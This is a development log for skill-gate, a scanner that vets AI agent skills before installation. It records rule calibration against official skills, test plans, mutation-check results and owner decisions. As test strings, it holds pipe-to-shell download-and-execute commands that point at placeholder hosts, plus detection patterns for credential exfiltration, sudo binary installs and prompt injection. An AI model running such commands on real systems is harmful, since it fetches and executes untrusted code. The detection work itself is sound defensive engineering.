  (b) updates: lock entries of a listed repo whose recorded sha differs from the repo's current commit. Updates are checked first, then new picks, each with
  `skill-gate check owner/repo@<sha> --skill <n> --path <folder>` (max `max_checks`; the rest is listed as not checked).
- Output `reports/radar-YYYY-MM-DD.md` (never overwritten): one card per checked skill (verdict, top 3 finding groups, the author's description marked as a claim, why listed,
  exact commands: PASS/REVIEW -> `check`, `try`, `install ... --token ...`; BLOCK -> `check` only, no token). All repo-supplied text is in one-line code spans.
  Plus repositories and budget sections. Shown new picks go to `radar/seen.json`. Radar never installs and writes only the report, `seen.json` and the cache.

## F3 closed (2026-12-14): owner answers

F3 approved. Real radar run on 2026-12-14 worked end to end: 12 of 20 API calls, 4 repos ok, 5 checks, digest written (the
`X-GitHub-Api-Version: 2022-11-28` header was accepted by GitHub). Deviations 1-7 accepted; the `discover()` rewrite accepted as a one-time exception
(recorded above). `.gitignore` for `radar/seen.json` and `reports/radar-*.md`: yes (done). DESIGN section 6 text: applied.
Also decided: deny `claude plugin update` via Bash like `install` (done below), apply the pending G4f DESIGN texts (done below).
Commits: "Add skill radar for trusted repos (F3)", then the G4f follow-ups, then this record with the G4g task.

Commits after F3: `13334ff` "Add skill radar for trusted repos (F3)", `f6a1964` "Deny claude plugin update and apply the pending G4f DESIGN
texts" (hook rule 2 + `permissions.deny` for `claude plugin update`, same regex pattern; known fail-closed cost as for `install`: a commit message
quoting `claude plugin update` is denied; `claude plugin marketplace update` is also denied because `update` follows `plugin ... marketplace`; no
mutation run for this one rule: the tests were red before the one-token change). Tests: 677 OK, 3 skipped.

## Task G4g (owner, 2026-12-14; NOT implemented, only recorded)

Usual rules: spec and failing tests first; `claude_hook.py`, `policy.py`, `model.py`, `scanner_map.py`, `scanner_pin.py`, `unicode_check.py`,
`try_project.py` are Claude-only; other modules through `tool/executor.sh`; mutation-check every decision; commit only after the owner's OK; no push.

**G1. Radar selection: round-robin across repos** (spec + tests by Claude, `radar.py::select` by Mistral).
- Observed: the first real run picked 5 skills, all from `anthropics/skills`, in alphabetical order (picks fill from the first repo until `max_picks`).
- Change: build the pick list by taking one unseen, not installed skill from each repo in `sources.json` order, then the second from each repo, and so on,
  until `max_picks` (a repo with fewer candidates simply drops out of the rotation). Order inside a repo stays by folder path.
- Later runs show the next picks instead of repeating: `radar/seen.json` already records shown picks (checked ones only; a pick that was not
  checked because `max_checks` was spent is NOT marked seen, so it comes back first). Verify with a test that two consecutive runs over the same
  fake repos return disjoint picks until the candidates run out, and that `max_checks < max_picks` does not make unchecked picks disappear.
- Tests: 4 repos with 3 skills each and `max_picks` 5 (expect repo1[0], repo2[0], repo3[0], repo4[0], repo1[1]); one repo with a single skill; a repo
  with an error or truncated tree drops out; duplicate names across repos (first in rotation wins); seen filtering inside the rotation; updates are unaffected.
- Open question for the owner (default): is it fine that an unchecked pick is retried first next time (default yes).

**G2. Calibration round 2 of skill-gate's OWN rules** (analysis and proposals only: NO change to a rule, `policy/default.json`, a floor, `scanner_map.py`
or the override logic without the owner's OK; the report goes to `reports/G4g-rules-calibration.md`).
- Trigger: the radar run of 2026-12-14 blocked two official Anthropic skills for reasons the owner cannot override (own rules `rule.*` and `structure.*`
  are not overridable, `policy.py::_overridable` accepts scanner issues and the hidden-text rule only):
  - `canvas-design` (`anthropics/skills`, `skills/canvas-design`): `structure.total_too_large` (5.5 MB against a limit of 5 MB), 55 structure findings
    (likely font files treated as binaries), plus `scanner.error` with a `referenced_uninspected` reason.
  - `claude-api` (`anthropics/skills`, `skills/claude-api`): `rule.exfiltration` CRITICAL x21 (scripts that read the API key from the environment and call
    the API, which is the skill's stated purpose) and `rule.pipe_to_shell` CRITICAL x3 in `.md` documentation, one of them in a sentence that warns against it.
- Work:
  1. Add both skills to the calibration set (`~/tools/skill-gate-calibration/<date>-g4g/`, same offline procedure as G4d: archives in `dl/`, a NEW
     `XDG_CACHE_HOME`, `unshare -rn`; network only through `skill-gate check`; raw data is untrusted, never executed; store captured reports only if the
     licences allow). Re-run the earlier 11 skills as a regression baseline.
  2. Analyse EVERY finding group of both skills: rule, file, line, what exactly triggers it (quote the matched text as data), whether it is a true red flag,
     and what the rule's author intended (read `rules.py`, `structure.py`, `policy/default.json` and the DESIGN text). List the files behind the 55 structure findings
     (name, size, type) and the `referenced_uninspected` paths.
  3. Propose, per case, one of: stays CRITICAL and never overridable; becomes HIGH and overridable; becomes REVIEW; or "scanner reason added to the R1
     allowlist". Owner's starting position:
     - stay CRITICAL, never overridable: pipe-to-shell in executable scripts, symlink escape, executable binaries, archives, unpinned source;
     - context dependent (candidates for HIGH overridable or REVIEW): passive assets such as fonts and images (size and "binary" findings),
       documentation-only matches (a `.md` file, a sentence that warns against the pattern), an environment credential sent to a fixed host.
  4. For every proposal state the detection logic it needs (e.g. file extension AND magic bytes for passive assets, markdown versus script context,
     a fixed-host allowlist and how it is pinned), the new false-negative risk it opens (what an attacker gains), the tests and mutation checks it needs, which
     modules it touches (`rules.py`, `structure.py`: Mistral; `policy.py`: Claude-only) and what DESIGN text changes. Say plainly where a proposal weakens
     a gate. A BLOCK on a trusted skill that no proposal makes overridable goes to the owner as an explicit question.
  5. Report format: a table skill x finding group x file:line x rule x current verdict x proposed treatment, then the proposals, then the verdicts after
     the proposals as a what-if (computed by hand or by a throwaway script on a COPY; the repo's rules stay unchanged).
- Then stop at the G4g checkpoint with the report and the owner questions (each with a recommended default).

## Status after G4g (2026-12-14, not committed; waiting for the owner's OK)

- G1 done: `radar.select` picks round-robin across repos (M run g4g-g1-a, exit 0, no Claude fix). 13 new tests, one test renamed and
  one assertion changed to the rotation order. Mutation check 17/17 caught. Tests: 690 OK, 3 skipped. DESIGN section 6 sentence
  proposed, not applied.
- G2 done as analysis only: `reports/G4g-rules-calibration.md`.
  - No rule, policy, floor, mapping or override logic changed.
  - The calibration re-run of the 12 earlier skills is identical to G4e.
  - The task premise was wrong: "x21 / x3" are category group counts. claude-api has 1 `rule.exfiltration`, 1 `rule.pipe_to_shell`,
    3 `rule.reviewer_prose`, 4 `rule.secret_paths` HIGH, 3 `structure.minified` and a `scanner.error`.
  - What-if: canvas-design becomes REVIEW with P1. claude-api stays a non-overridable BLOCK unless own HIGH rules become overridable
    (P6/P6'), and even then it is BLOCK.
  - Broad P6 would make the `injection` reference fixture overridable, so P6' is recommended.
  - Owner questions 1-11 are at the end of the report.

## G4g closed (2026-12-14): owner answers

G4g approved and committed: `9e86d8c` "Rotate radar picks across repos and record G4g rules calibration".
Answers to the questions in `reports/G4g-rules-calibration.md`:
1. A pick left unchecked by the check budget is not marked seen and goes first in the next run: yes (as implemented).
2. DESIGN section 6 round-robin sentence: yes (applied with this record).
3. P1a/b/c: yes, with the conditions in task G4h below.
4. P2: yes. Plus a new own rule for an unchecksummed binary installed with sudo, if simple (task G4h).
5. P3: yes, without a host allowlist. 6. P4: yes. 7. P5: yes.
8. P6' (narrow): yes. This reverses the owner's G4d R5 decision for exactly two own rule ids. Own CRITICAL rules stay never overridable.
9. A read-only grep of the pinned SkillSpector clone before P1c: yes.
10. Radar description from the first 64 KiB of SKILL.md, and per-rule counts in the digest: yes.
11. Order: P2+P5 -> P1 -> P3 -> P4 -> P6' -> a new full calibration.
Also: the Sonnet-session question "an unchecked pick is not marked as seen": yes. The fail-closed denial of
`claude plugin marketplace update` stays.

## Task G4h (owner, 2026-12-14; NOT implemented, only recorded)

Usual rules apply:
- Spec and failing tests first. Mutation-check every decision.
- `claude_hook.py`, `policy.py`, `model.py`, `scanner_map.py`, `scanner_pin.py`, `unicode_check.py` and `try_project.py` are
  Claude-only. Other modules go through `tool/executor.sh`, one concern per run.
- `policy/default.json` changes only as written here.
- Commit only after the owner's OK. No push.
Details and evidence for each proposal: `reports/G4g-rules-calibration.md`, section "Proposals".

**H1. P2 + P5 (first).**
- P2: `rule.pipe_to_shell` requires at least one non-space argument between `curl`/`wget` (or `irm`/`iwr`) and the pipe. It stays
  CRITICAL and never overridable in every file type, markdown included.
  - Test strings that must still match: `curl $U | sh`, `curl "$(cat u)" | sh`,
    `curl -fsSL https://x.example.invalid/i.sh | bash`, `wget -qO- x | sh`, `iwr https://x | iex`.
  - Strings that no longer match: `curl | sh`, `curl|sh`, `curl  |  sudo bash`, `irm | iex`.
- P5: add `reference_unresolved` to `scanners.PARTIAL_ALLOWED_REASONS`.
  - Tests: allowed alone; next to an unknown reason it stays `scanner.error`; next to `obfuscated_instruction_text` it takes the
    G4e E2 path.
  - DESIGN 4.1 step 4: name the third reason.
- P2b, only if simple: a new own rule for "download a binary and install it with sudo without a checksum". HIGH, overridable. The
  test case is claude-api `shared/anthropic-cli.md:23-24`: a `curl -fsSL "https://..." \` line continued by
  `  | sudo tar -xz -C /usr/local/bin ant`.
  - Proposed detection:
    - join backslash-continued lines;
    - match `curl`/`wget` piped into `sudo` followed by `tar`, `install`, `cp`, `mv`, `dd` or `tee` with a target under `/usr`,
      `/opt`, `/bin` or `/sbin`;
    - no `sha256sum`, `shasum` or `gpg --verify` in the same block;
    - category `privilege`.
  - Its overridability needs the P6' allowlist in `policy.py` (Claude). Until P6' lands it is a non-overridable BLOCK. Without
    P6', the category would have to be `privilege`, where HIGH is only REVIEW. Decide the order at spec time and say which.
  - If it is not simple (more than about 40 lines, or false positives on the 14 calibration skills): do not build it. Document it
    instead as a known gap in DESIGN 4.1 step 3 and in the README.

**H2. P1a/b/c: passive assets** (`structure.py` and `scanners.py`: Mistral; the policy limit key in `policy.py`: Claude).
- Before P1c: a read-only grep of the pinned SkillSpector clone (`~/tools/skillspector` at the pinned commit) for
  `referenced_uninspected`: what emits it and what its ledger entry names. Record the evidence in the spec. No other files read,
  nothing run.
- The asset type is verified **by content (magic bytes) and never by extension alone**:
  - the file's first bytes must match a known font or raster image signature: TrueType `00 01 00 00` / `true`, `OTTO`, `wOFF`,
    `wOF2`, the PNG signature, `FF D8 FF`, `GIF87a` / `GIF89a`, ICO `00 00 01 00`;
  - the extension must agree with that signature. A mismatch is not an asset;
  - SVG and PDF are never assets.
- The relaxation applies only when the skill contains **no executable script**: no file with a script suffix, no file starting
  with `#!`, and no file with an executable bit. Otherwise every binary keeps today's `structure.binary` CRITICAL.
- P1a: a verified asset gives `structure.passive_asset` MEDIUM (REVIEW).
- P1b: verified assets have their own limit. New policy limit `max_asset_total_bytes` = 20971520 (20 MB) in `default.json`; it is
  validated as a positive integer. Their bytes do not count toward `max_total_bytes`. Over the limit: `structure.assets_too_large`
  CRITICAL.
- P1c: `referenced_uninspected` is accepted next to the R1 allowlist only if the report has at least one scope exclusion, and every
  scope exclusion is `binary_content` on a verified asset. `run_skillspector` gets an `is_passive_asset(rel)` callback, like
  `hidden_text`.
- Tests:
  - per signature: matching, non-matching, and wrong extension;
  - an asset with the exec bit;
  - an asset next to `.py`, and next to an extensionless `#!` file;
  - the budget at the limit and one byte over;
  - P1c with a non-asset exclusion, with a non-`binary_content` exclusion, and with no exclusions.
- DESIGN 4.1 step 2 and step 4 texts as in the report.

**H3. P3: comment lines and an honest env note** (`rules.py`: Mistral).
- In a script, a `rule.secret_paths` match on a comment-only line gives MEDIUM, and it does not count as the secret side of
  `rule.exfiltration`.
  - Comment means `#` for sh, bash, zsh, py, rb, pl and ps1; `//` for js, mjs, cjs and ts; both for php.
  - A shebang on line 1 is not a comment.
- New `rule.env_credential_network` MEDIUM (category exfiltration, so REVIEW): a code line reads a credential-named environment
  variable (KEY, TOKEN, SECRET, PASSWORD, CREDENTIAL via `os.environ[...]`, `os.environ.get(`, `os.getenv(`, `process.env.`) in a
  script that uses the network.
- No host allowlist.
- The 2 noisy-legit tests change on purpose.
- DESIGN 4.1 step 3 text as in the report.

**H4. P4: long prose lines** (`structure.py`: Mistral).
- In `.md`, `.markdown` and `.txt`, a line over `max_line_length` with at least 10% whitespace gives `structure.long_line` MEDIUM.
- Everything else stays `structure.minified` HIGH.
- Tests at 9% and 10% whitespace; `.md` versus `.js` with the same line.

**H5. P6': two own HIGH rules become overridable** (`rules.py`: Mistral; `policy.py`: Claude).
- `rules.py`: a `REVIEWER` match in the root `SKILL.md`, or on a line inside an HTML comment (unterminated comments run to the end
  of the file), becomes `rule.reviewer_prose_hidden` CRITICAL (prompt_injection). Other matches stay `rule.reviewer_prose` HIGH.
- `policy.py::_overridable`: only `rule.reviewer_prose` HIGH and `rule.secret_paths` HIGH, with source `skill-gate`, become
  overridable. Every own CRITICAL rule and every other `rule.*`, `structure.*`, `source.*` and scanner-error finding stays never
  overridable.
- **Tests must prove** that the `injection` and `script-exfil` fixtures stay non-overridable, both with the FakeScanner and with
  the real SkillSpector captures in `tests/fixtures/skillspector-v2.13.9/`.
- The intended changes to existing tests are listed in the report. `test_our_own_findings_are_never_overridable` keeps every case
  except `rule.secret_paths` HIGH, and gains `rule.reviewer_prose_hidden` CRITICAL.
- **Override output:** `check` (and the install/adopt override path) shows the total number of findings the owner has to read,
  before the override command. That is the blocking findings, plus REVIEW findings counted separately, e.g. "Override needs your
  review of 29 blocking and 16 other findings".
- DESIGN 4.2: record the reversal explicitly with the date and the reason, e.g.:
  "2026-12-14 (owner, G4g): `rule.reviewer_prose` HIGH (visible text outside SKILL.md) and `rule.secret_paths` HIGH become
  overridable; this reverses G4d R5 for these two ids only, because the official anthropics/skills claude-api could otherwise
  never be installed. Own CRITICAL rules stay never overridable."

**H6. Radar fixes** (`radar.py`: Mistral).
- `read_description` reads only the first 64 KiB of SKILL.md (claude-api's SKILL.md is 114,980 B and showed "none").
- The digest's group line names the per-rule counts, e.g. "exfiltration: rule.exfiltration x1, skillspector.E1 x15,
  skillspector.E4 x5".

**H7. README (Slovak, owner approves the text).** State plainly that neither skill-gate's rules nor SkillSpector detect a real
"credential from the environment sent over the network" flow. Example: claude-api `shared/latency-optimization/latency_probe.py`
reads `ANTHROPIC_API_KEY` and posts to the API, and gets no finding. The new MEDIUM env note is a hint, not detection.

**H8. New full calibration**, offline from the stored copies:
- the archives in `~/tools/skill-gate-calibration/2026-12-12/dl/`, a new `XDG_CACHE_HOME`, `unshare -rn`, all 14 checks;
- compare against the what-if table in the report (expected: canvas-design REVIEW, claude-api overridable BLOCK, the other 12
  unchanged);
- explain every difference.

Then stop at the G4h checkpoint.

## Status after G4h (2026-12-14, not committed; waiting for the owner's OK)

Branch `agent/20261212-093927`, base `7d56c64`. Tests: **789 OK, 3 skipped** (was 690). Real-scanner tests
(`SKILL_GATE_REAL_SCANNER=1`, `unshare -rn`): 3/3 OK at clean `7d56c64` before any change, and 3/3 OK at the end.

**Who wrote what.** Owner instruction in this session: "Policy, floors, override and own-rule logic are yours". So, deviating
from the task text (which gave `rules.py` to Mistral), Claude wrote `rules.py` (P2, P2b, P3, P6' rules part), `policy.py`
(limit key, `_overridable`) and `policy/default.json`. Mistral wrote `scanners.py`, `structure.py`, `gate.py`, `cli.py` and
`radar.py`: **7 runs, all exit 0, all passed review without a Claude fix** (`g4h-p5-a`, `g4h-p1ab-a`, `g4h-p1c-a`, `g4h-p4-a`,
`g4h-h5-cli-a`, `g4h-h6-desc-a`, `g4h-h6-digest-a`; logs in `/tmp/skilleto-guard-executor/`). Specs and failing tests came first
in every case.

**H1.**
- P2: `pipe_to_shell` needs a non-space argument after curl/wget/irm/iwr. All 9 owner strings tested, plus `curl"u"|sh` and `iwr"u"|iex`
  (they kill the `\s+`->`\s*` mutant).
- P5: `reference_unresolved` added to `PARTIAL_ALLOWED_REASONS`.
- P2b built: `rule.sudo_binary_install` HIGH, category `privilege` (REVIEW).
  - ~25 lines.
  - A false-positive scan of the 14 calibration skills found exactly one hit, the target `shared/anthropic-cli.md:23-24`.
  - Detection runs on backslash-joined logical lines with three linear searches: downloader, then
    `| sudo [flags] tar|install|cp|mv|dd|tee`, then a target under `/usr` `/opt` `/bin` `/sbin`. No `sha256sum` / `shasum` /
    `gpg --verify` may appear on the logical line.
  - The first version (one pattern with nested `.*`) hung for >120 s on a 500 KB line, so it was rewritten before any commit.
  - Order decision: P2b came before P6', and P6' is exactly two ids, so P2b is REVIEW, not an overridable BLOCK (owner question 1).
  - Self-review fix after the H8 run: joining continued lines was quadratic (~3 s for 50,000 continued lines); now a list join
    (0.01 s), with a timing test. Same output, so the H8 results stay valid.
**H2.**
- P1a/b: `structure.passive_asset` MEDIUM.
  - Signature by extension, checked case-insensitively.
  - The skill must have no script suffix (files and symlinks), no `#!` file, no executable bit and no unreadable file.
  - A text-decodable asset is still text-scanned.
  - Budget `limits.max_asset_total_bytes` = 20971520 is required by `validate_policy`. Over it: `structure.assets_too_large` CRITICAL.
  - Asset bytes do not count toward `max_total_bytes`. `max_file_bytes` still applies.
  - `StructureReport.assets` is the single classifier. `gate.py` passes `rel in report.assets` to the scanner.
- P1c: `referenced_uninspected` is allowed (R1 path and E2 path) only if `scope_exclusions` is a non-empty list, and every entry is
  `binary_content` on a path where the callback returns exactly `True`.
- SkillSpector evidence (read-only grep of `~/tools/skillspector`, HEAD = pinned `9af0123...`), three emitters:
  - `build_context.py:3135`: a reference whose target is uninspected (path = referencing file; the canvas-design case);
  - `build_context.py:1762`: a referenced excluded artifact (path = artifact);
  - `bundled_execution_surface.py:2046-2062`: plugin-manifest hook paths.

  The decision rests on the exclusions plus the no-script condition, so the third emitter cannot point at a script in the skill.
**H3.**
- P3: secret paths on comment-only lines are MEDIUM and do not feed `rule.exfiltration`.
  - Comment marker `#` for sh/bash/zsh/py/rb/pl/ps1, for other `#!` files and for php; `//` for js/mjs/cjs/ts and php.
  - A shebang on line 1 is code.
- New `rule.env_credential_network` MEDIUM (exfiltration). It needs a code line plus network in the same script. One finding per
  file, at the first read.
- Changed on purpose:
  - `test_noisy_legit_fixture_is_only_network` was renamed to `..._is_only_medium` and now expects the note;
  - `test_noisy_legit_findings_are_grouped` now expects the groups `["exfiltration", "network"]`, still REVIEW.
  - No other test used the fixture in a way that broke.
**H4.** P4 adds `structure.long_line` MEDIUM (category `structure`) in `.md`, `.markdown` and `.txt` files, when
`whitespace * 10 >= length`.
- At most one per file. The scan continues after it, so a later blob in the same file is still `structure.minified` HIGH.
- The first minified line still ends the file's scan.

**H5.**
- P6' in `rules.py`: `rule.reviewer_prose_hidden` CRITICAL for the root `SKILL.md`, and for lines that open, lie inside or close an
  HTML comment (unterminated to the end of the file). It is a linear line state machine.
- P6' in `policy.py::_overridable`: source `skill-gate` with exactly
  (`rule.reviewer_prose`, `prompt_injection`) or (`rule.secret_paths`, `credential_access`), at severity exactly HIGH.
  Not at MEDIUM even under a stricter policy, and not in another category.
- `injection` and `script-exfil` stay non-overridable. Tested with the FakeScanner and with the real v2.13.9 captures.
- Override output (`check` and `adopt`), before the command:
  - "owner override possible: every blocking finding is overridable (scanner issues HIGH or lower, scanner.obfuscated_text, or
    skill-gate's rule.reviewer_prose / rule.secret_paths HIGH)";
  - "Override needs your review of N blocking and M other findings; read them all, then run:".

  Counts are the collapsed findings, and M = the REVIEW reasons. The `install --override` success line is unchanged.
- Tests changed on purpose: `test_injection_fixture` (now `_hidden` CRITICAL), `test_our_own_findings_are_never_overridable`
  (drops `rule.secret_paths` HIGH, gains `rule.reviewer_prose_hidden` CRITICAL), and the two CLI override-text assertions.
**H6.**
- `read_description` reads at most 65536 bytes. A multi-byte character cut at the end is dropped (1-3 bytes). Invalid UTF-8
  elsewhere still gives None.
- Group lines read `<cat>: N findings (<rule> xK, ...; at most 5, "+M more rules"); top: ...`.

**Mutation checks** (on copies outside the repo; runner and mutant lists in
`~/tools/skill-gate-calibration/2026-12-14-g4h/mutations/`): 141 mutants. **139 killed, 2 equivalent**:
- P1c: removing the `is_passive_asset is None` guard (calling `None` raises, `except` returns False);
- P6': the own-source branch falling through to the scanner branch (that branch requires source `skillspector`).

Eight test cases were added after a mutant survived: `iwr"u"|iex`, an unreadable file during the asset check, non-iterable
`scope_exclusions` (5, True), a 9-in-95 whitespace line, a second minified line, MEDIUM own findings under a stricter policy, the
byte-65537 frontmatter and a short file with a bad last byte. Per area:
| Area | Mutants | Killed |
|---|---|---|
| P2 / P2b | 28 | 28 |
| P5 | 1 | 1 |
| P1a/b | 24 | 24 (one re-run on the adopt path) |
| P1c | 13 | 12 (+1 equivalent) |
| P3 | 26 | 26 |
| P4 | 14 | 14 |
| P6' rules + policy | 20 | 19 (+1 equivalent) |
| CLI counts | 5 | 5 |
| H6 radar | 10 | 10 |

**H8 calibration** (`~/tools/skill-gate-calibration/2026-12-14-g4h/`).
- Setup: archives from `2026-12-12/dl`, a new `XDG_CACHE_HOME`, `unshare -rn`, the 14 invocations of G4g. 3 min 7 s.
- Executable bits were removed from the cache afterwards (12 files).
- Before = `2026-12-14-g4g/out`. `*` = overridable BLOCK. The tree hash is identical for all 14.
- Table script: `scripts/compare.py <g4g/out> <g4h/out>`; the P2b false-positive scan: `scripts/p2b_fp_scan.py <skill dir>`.

| Skill | Before (G4g) | After (G4h) | Blocking | REVIEW findings | What changed |
|---|---|---|---|---|---|
| canvas-design | BLOCK | **REVIEW** | 56 -> 0 | 0 -> 55 | 54 x `structure.binary` -> `structure.passive_asset`; `total_too_large` gone; `scanner.error` -> `scanner.partial` (P1c) |
| claude-api | BLOCK | **BLOCK\*** | 13 -> 29 | 11 -> 68 | pipe gone (P2), exfiltration gone and 3 secret_paths -> MEDIUM (P3), 3 minified -> long_line (P4), `scanner.error` -> partial (P5) so 22 scanner issues return at full severity + 3 `scanner.obfuscated_text`; + `rule.sudo_binary_install` HIGH (REVIEW), + env note MEDIUM |
| frontend-design | REVIEW | REVIEW | 0 | 1 | none |
| skill-creator | BLOCK\* | BLOCK\* | 4 | 6 | none |
| webapp-testing | REVIEW | REVIEW | 0 | 4 | none |
| brainstorming | REVIEW | REVIEW | 0 | 5 -> 6 | + `rule.env_credential_network` MEDIUM (`process.env.BRAINSTORM_TOKEN_FILE`) |
| systematic-debugging | BLOCK\* | BLOCK\* | 3 | 3 | none |
| writing-skills | BLOCK\* | BLOCK\* | 6 | 2 | none |
| caveman (no `--path`) | exit 30 | exit 30 | - | - | none (ambiguous name) |
| caveman `skills/caveman` | PASS | PASS | 0 | 0 | none |
| caveman `plugins/.../caveman` | PASS | PASS | 0 | 0 | none |
| find-skills | REVIEW | REVIEW | 0 | 1 | none |
| grill-me | PASS | PASS | 0 | 0 | none |
| react-best-practices | BLOCK\* | BLOCK\* | 1 | 6 | none |

Comparison with the G4g what-if:
- It matches in every verdict and `overridable` flag.
- claude-api has 29 blockers: 22 scanner + 3 `scanner.obfuscated_text` + 3 `rule.reviewer_prose` + 1 `rule.secret_paths`
  (`prefix_diff.py:1392`), the number the what-if predicted.
- Differences, all explained by G4h additions the what-if did not model:
  - `rule.sudo_binary_install` (P2b) on claude-api;
  - the env note sits on `drop_block_probe.py:452` (a code line);
  - `latency_probe.py` still gets no env note (the name is in a loop variable; see H7).
- The CLI prints "Override needs your review of 29 blocking and 68 other findings". The owner's example said 16; 68 is the
  real REVIEW count (MEDIUM and up).

**DESIGN applied** (G4h-approved texts only):
- 4.1 step 2: passive assets, asset budget, long prose lines;
- 4.1 step 3: comment-line secrets and the env note;
- 4.1 step 4: `reference_unresolved`, `referenced_uninspected` under the P1c condition, "next to those";
- 4.2: the dated P6' reversal, `rule.reviewer_prose_hidden`, the count line, and "(two exceptions since G4h, below)".

Proposed, NOT applied, for 4.1 step 3: "a download piped into `sudo tar|install|cp|mv|dd|tee` with a target under /usr, /opt,
/bin or /sbin and no checksum or signature check on the same logical line is HIGH `privilege` (REVIEW; G4h P2b)".

**H7 README text (Slovak, proposal; the README is not changed):**
> **Čo skill-gate nezachytí: prístupové údaje z prostredia odoslané po sieti.** Ani pravidlá skill-gate, ani SkillSpector
> v statickom režime nesledujú, kam dáta tečú. Skript, ktorý si prečíta kľúč z premennej prostredia a pošle ho po sieti, preto
> nemusí dostať žiadny nález. Príklad: oficiálny skill `claude-api` (anthropics/skills) obsahuje
> `shared/latency-optimization/latency_probe.py`, ktorý číta `ANTHROPIC_API_KEY` a volá API, a nedostane žiadny nález.
> Pravidlo `rule.env_credential_network` (MEDIUM, REVIEW) je len upozornenie, nie detekcia. Zachytí iba priame čítanie premennej,
> ktorej meno obsahuje KEY, TOKEN, SECRET, PASSWORD alebo CREDENTIAL, a to len v skripte, ktorý používa sieť. Meno uložené
> v premennej nezachytí. Skripty v skille s verdiktom REVIEW si preto vždy prečítaj sám.

**Adopt path:** the cache copy keeps file modes (`copytree`/`copy2`). Two adopt tests show that the font skill is REVIEW
and that an exec bit makes it BLOCK. Pre-existing: the tree hash does not include file modes (`treehash.py`), so a `chmod +x`
after `check` does not invalidate the token (owner question 7).

**Not verified:**
- Online behaviour: everything ran offline from the stored archives.
- P1c on a real report from the second and third emitter: only the canvas-design shape was seen live; the others are covered by
  synthetic tests.
- Font and image parser exposure in whatever renderer the agent uses.
- That `.otf` files with TrueType outlines (`00 01 00 00`) occur in real skills. They stay BLOCK (signature mismatch).
- The installed copy `~/.local/share/skill-gate` is older (no radar, no G4h). An owner-edited runtime policy without
  `max_asset_total_bytes` fails closed with "invalid policy" once the new code is installed. `install.sh` replaces the
  policy file together with the code.

**Owner questions (recommended default first):**
1. P2b stays HIGH `privilege` = REVIEW. Alternative: a blocking category plus a third id in `OWN_OVERRIDABLE` (overridable BLOCK).
   **Default: keep REVIEW** (P6' stays exactly two ids; scanner TM2 on the same lines is also privilege).
2. `curl ... \` + newline + `| sh` evades `rule.pipe_to_shell` (it checks physical lines; P2b already joins continuations).
   **Default: yes, a small follow-up in `rules.py`**: apply `PIPE_SHELL` to logical lines too, with tests.
3. Pre-existing slowness: `PIPE_SHELL` takes ~100 s on one 490 KB line of `curl a curl a ...` (the pre-G4h pattern took the same
   101 s). The gate does not fail open, it is only slow. **Default: a separate follow-up** with a linear matcher and a timing test.
4. Apply the P2b DESIGN 4.1 step 3 sentence above. **Default: yes.**
5. Approve the H7 README text above. **Default: yes, as written.**
6. Update the installed runtime with `install.sh` from this checkout after the commit. **Default: yes.**
7. File modes in the tree hash: P1 relies on "no exec bit" at check time, but a later `chmod` does not change the hash or
   the token. **Default: no change now.** Adding modes would change every stored tree hash, so `audit` would flag all
   installed skills. Record it as a known limit (an agent that can `chmod` can also write files).

Minor notes:
- The two timing tests use a 2.0 s wall-clock limit and could be flaky on a very slow machine.
- The digest line keeps the finding count and the "top:" part around the owner's "e.g." format.
- The H8 run came before the `_logical_lines` refactor; the output is identical.
- `docs/G1-skill-gate.md:17` ("no overrides") has been stale since G4d. It is a historical phase doc and was not changed.

## G4h owner answers (2026-12-14) and close of G4

G4h approved and committed as `7bf0af8` ("Apply G4h rule calibration (P1-P6', P2b, radar fixes)").
1. P2b stays REVIEW (HIGH `privilege`).
2. Joined-line `pipe_to_shell`: yes, a small G5 task (G5a).
3. `PIPE_SHELL` performance: yes, a G5 task (G5a).
4. The P2b sentence is applied to DESIGN 4.1 step 3.
5. The H7 text is applied to README.md now, as the section "Čo skill-gate nezachytí". The owner does the final read before
   publishing in G5; G5b carries it into README.sk.md and an English version into README.md.
6. The owner updates the installed runtime after the commit.
7. "The tree hash ignores file modes" is a known limit for v0.1, recorded in DESIGN 5 (honest limits). No code change.

G4 is complete. The plan for G5 is in `reports/HANDOFF_G5.md`.
